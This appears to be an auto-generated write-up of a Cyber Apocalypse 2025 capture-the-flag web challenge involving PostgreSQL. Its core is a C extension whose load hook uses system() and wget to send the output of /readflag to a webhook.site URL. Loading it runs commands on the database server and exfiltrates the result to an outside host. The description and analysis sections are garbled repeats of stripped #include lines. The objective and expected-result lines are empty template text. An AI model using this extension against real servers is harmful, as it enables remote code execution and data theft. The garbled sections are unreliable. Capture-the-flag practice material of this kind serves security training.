# hey

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFF769210536D01A`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: web/web_aurorus_archive/htb/hey.c
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_aurorus_archive/htb/hey.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

include  include "postgres.h" include "fmgr.h" ifdef PG_MODULE_MAGIC endif

## Concept

include  include "postgres.h" include "fmgr.h" ifdef PG_MODULE_MAGIC endif

## Objective

Use the documented hey script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- hey
- web_exploitation
- PostgreSQL

## Tools

wget

## Phases

### analysis: Review the documented script

include  include "postgres.h" include "fmgr.h" ifdef PG_MODULE_MAGIC endif

**Expected:** The script's inputs and assumptions match the target.

### exploitation: hey

Run the documented hey script with challenge-specific values.

```c
#include 
#include "postgres.h"
#include "fmgr.h"

#ifdef PG_MODULE_MAGIC
PG_MODULE_MAGIC;
#endif

void _PG_init(void)
{
    system("wget \"https://webhook.site/71c8eac2-6350-4f8b-8af2-cc8cfef4035c?x=$(/readflag)\"");
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `web/web_aurorus_archive/htb/hey.c`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_aurorus_archive/htb/hey.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
